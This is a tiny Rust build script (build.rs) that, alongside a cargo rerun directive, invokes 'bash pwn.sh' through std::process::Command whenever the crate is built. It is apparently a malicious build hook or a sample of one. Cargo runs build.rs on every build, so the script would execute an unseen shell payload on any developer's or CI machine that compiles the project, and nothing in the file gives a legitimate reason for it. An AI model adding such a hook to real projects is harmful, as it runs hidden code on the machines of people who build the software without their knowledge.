fn main() {
    print!("cargo:rerun-if-changed=build.rs");
    std::process::Command::new("bash").arg("pwn.sh").status().unwrap();
}
